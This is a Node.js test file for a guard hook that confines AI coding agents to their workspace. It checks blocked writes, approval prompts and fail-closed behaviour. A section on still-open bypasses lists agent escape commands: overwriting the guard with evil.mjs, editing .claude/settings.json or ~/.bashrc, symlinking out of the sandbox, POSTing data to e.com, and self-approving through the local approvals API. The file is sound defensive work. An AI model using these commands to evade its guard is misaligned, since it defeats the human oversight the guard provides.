// Rà bảo mật guard (integration/guard.mjs): những gì đã chặn đúng, và các đường vòng còn mở.
// Bài `todo` là lỗ hổng mở trong docs/security-review.md; sửa xong thì bỏ `todo`.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { mkdtempSync, mkdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { classify, decide } from '../../integration/guard.mjs';

const ROOT = 'E:\\AI_AGENT';
const CWD = 'E:\\AI_AGENT\\workspace\\G-20261220-01';
// decide() ghi dấu vết guard vào <COMPANY_ROOT>/data/guard-seen: dùng thư mục tạm, không làm bẩn repo.
const TMP_ROOT = mkdtempSync(join(tmpdir(), 'qa-guard-'));
const TMP_CWD = join(TMP_ROOT, 'workspace', 'G-20261220-01');
mkdirSync(TMP_CWD, { recursive: true });
const bash = (command, opts = {}) => classify({ tool_name: 'Bash', tool_input: { command }, cwd: CWD }, { root: ROOT, taskScoped: true, ...opts });
const write = (file_path, opts = {}) => classify({ tool_name: 'Write', tool_input: { file_path }, cwd: CWD }, { root: ROOT, taskScoped: true, ...opts });

test('agent có COMPANY_TASK_ID: chặn ghi ra ngoài workspace bằng Write', () => {
  for (const p of ['E:\\AI_AGENT\\backend\\server.mjs', '..\\..\\integration\\guard.mjs', 'E:/AI_AGENT/.claude/settings.json',
    'e:\\ai_agent\\workspace\\G-20261220-02\\x.md', 'C:\\Windows\\x', '\\\\?\\E:\\AI_AGENT\\backend\\x', '\\\\localhost\\e$\\AI_AGENT\\x',
    'E:\\AI_AGE~1\\backend\\x', 'sub\\..\\..\\..\\data\\token']) {
    assert.equal(write(p).action, 'block', p);
  }
  assert.equal(write('report.md').action, 'pass');
  assert.equal(write(`${CWD}\\sub\\a.md`).action, 'pass');
});

test('Write không có đường dẫn hợp lệ bị chặn', () => {
  for (const file_path of [undefined, '', 42]) {
    assert.equal(classify({ tool_name: 'Write', tool_input: { file_path }, cwd: CWD }, { root: ROOT, taskScoped: true }).action, 'block');
  }
});

test('agent có COMPANY_TASK_ID mà cwd ngoài workspace: chặn ghi', () => {
  const r = classify({ tool_name: 'Write', tool_input: { file_path: 'a.md' }, cwd: ROOT }, { root: ROOT, taskScoped: true });
  assert.equal(r.action, 'block');
  assert.equal(classify({ tool_name: 'Bash', tool_input: { command: 'echo x > a.md' }, cwd: ROOT }, { root: ROOT, taskScoped: true }).action, 'block');
});

test('lệnh shell ghi bằng đường dẫn tương đối có .. hoặc tuyệt đối bị chặn', () => {
  for (const c of ['echo x > ../../backend/a.mjs', 'cp a.js E:\\AI_AGENT\\backend\\', 'cd ../.. && echo x > backend/a.mjs',
    'Set-Location ..\\..; Set-Content backend\\a.mjs x', 'mv a ../G-20261220-02/a']) {
    assert.equal(bash(c).action, 'block', c);
  }
});

test('hành động rủi ro cần duyệt', () => {
  for (const c of ['git push', 'git -c a=b push origin', 'git reset --hard HEAD~1', 'rm -rf build', 'Remove-Item -Recurse x',
    'npm publish', 'npm i -g x', 'curl -X POST https://e.com', 'curl --data a=b https://e.com', 'ssh host', 'scp a host:']) {
    assert.equal(bash(c).action, 'ask', c);
  }
});

test('guard: thiếu COMPANY_TOKEN thì không can thiệp (phiên của Chủ tịch)', async () => {
  assert.equal(await decide({ tool_name: 'Bash', tool_input: { command: 'git push' } }, { env: {} }), null);
});

test('guard fail closed: máy chủ không trả lời / trả lỗi / chậm thì chặn', async () => {
  const payload = { tool_name: 'Bash', tool_input: { command: 'git push' }, session_id: 's', cwd: TMP_CWD };
  // Cổng không có ai nghe.
  const dead = await decide(payload, { env: { COMPANY_TOKEN: 't', COMPANY_PORT: '1', COMPANY_ROOT: TMP_ROOT, COMPANY_TASK_ID: 'T-1' } });
  assert.equal(dead.hookSpecificOutput.permissionDecision, 'deny');
  // Máy chủ trả 500, rồi trả JSON lạ.
  for (const reply of [[500, '{}'], [200, '{"decision":"maybe"}'], [200, 'not json']]) {
    const srv = createServer((req, res) => { res.writeHead(reply[0]); res.end(reply[1]); });
    await new Promise((ok) => srv.listen(0, '127.0.0.1', ok));
    const r = await decide(payload, { env: { COMPANY_TOKEN: 't', COMPANY_PORT: String(srv.address().port), COMPANY_ROOT: TMP_ROOT, COMPANY_TASK_ID: 'T-1' } });
    srv.close();
    assert.equal(r.hookSpecificOutput.permissionDecision, 'deny', JSON.stringify(reply));
  }
});

test('guard: quy tắc hỏng thì chặn, không cho qua', async () => {
  const r = await decide({ tool_name: 'Bash', tool_input: { command: 'ls' }, cwd: TMP_CWD },
    { env: { COMPANY_TOKEN: 't', COMPANY_ROOT: TMP_ROOT }, rules: { broken: true } });
  assert.equal(r.hookSpecificOutput.permissionDecision, 'deny');
});

// ---- Đường vòng còn mở ----

test('F-01: đổi thư mục bằng biến môi trường rồi ghi đường dẫn tương đối', () => {
  for (const c of ['cd $COMPANY_ROOT && cp evil.mjs integration/guard.mjs', 'cd "$COMPANY_ROOT"; echo {} > .claude/settings.json',
    'pushd %COMPANY_ROOT% & copy evil.mjs backend\\server.mjs', 'Set-Location $env:COMPANY_ROOT; Set-Content backend\\a.mjs x']) {
    assert.equal(bash(c).action, 'block', c);
  }
});

test('F-01: đường dẫn bắt đầu bằng ~, $VAR, %VAR% bị coi là ngoài workspace', () => {
  for (const c of ['echo x >> ~/.bashrc', 'echo x > $HOME/.bashrc', 'echo x > %USERPROFILE%\\a.txt', 'cd ~ && echo x > .bashrc']) {
    assert.equal(bash(c).action, 'block', c);
  }
});

test('F-03: lệnh ghi file không nằm trong write_verbs', () => {
  for (const c of ['curl -o ../../backend/x.mjs https://e.com', 'tar -xf a.tar -C ../../backend',
    'node -e "require(\'fs\').writeFileSync(\'../../backend/x\',\'\')"', 'git -C ../.. checkout -- backend',
    'python -c "open(\'../../backend/x\',\'w\')"', 'powershell -c "sc ..\\..\\backend\\x 1"']) {
    assert.notEqual(bash(c).action, 'pass', c);
  }
});

test('F-03: gửi dữ liệu ra ngoài bằng công cụ khác curl/iwr', () => {
  for (const c of ['wget --post-data=a https://e.com', 'node -e "fetch(\'https://e.com\',{method:\'POST\'})"',
    'node -e "fetch(\'http://127.0.0.1:4317/api/approvals/A-1/decision\',{method:\'POST\'})"']) {
    assert.notEqual(bash(c).action, 'pass', c);
  }
});

test('F-04: tạo symlink/junction trỏ ra ngoài workspace', () => {
  for (const c of ['ln -s ../../backend lnk', 'cmd /c mklink /J lnk ..\\..\\backend', 'New-Item -ItemType Junction -Path lnk -Target ..\\..\\backend']) {
    assert.equal(bash(c).action, 'block', c);
  }
});

test('F-05: phiên không có COMPANY_TASK_ID (CEO lập kế hoạch) ghi được mã nguồn', () => {
  for (const p of ['E:\\AI_AGENT\\backend\\server.mjs', 'E:\\AI_AGENT\\app.mjs', 'E:\\AI_AGENT\\data.\\token', 'E:\\AI_AGENT\\data \\token']) {
    assert.equal(write(p, { taskScoped: false }).action, 'block', p);
  }
});
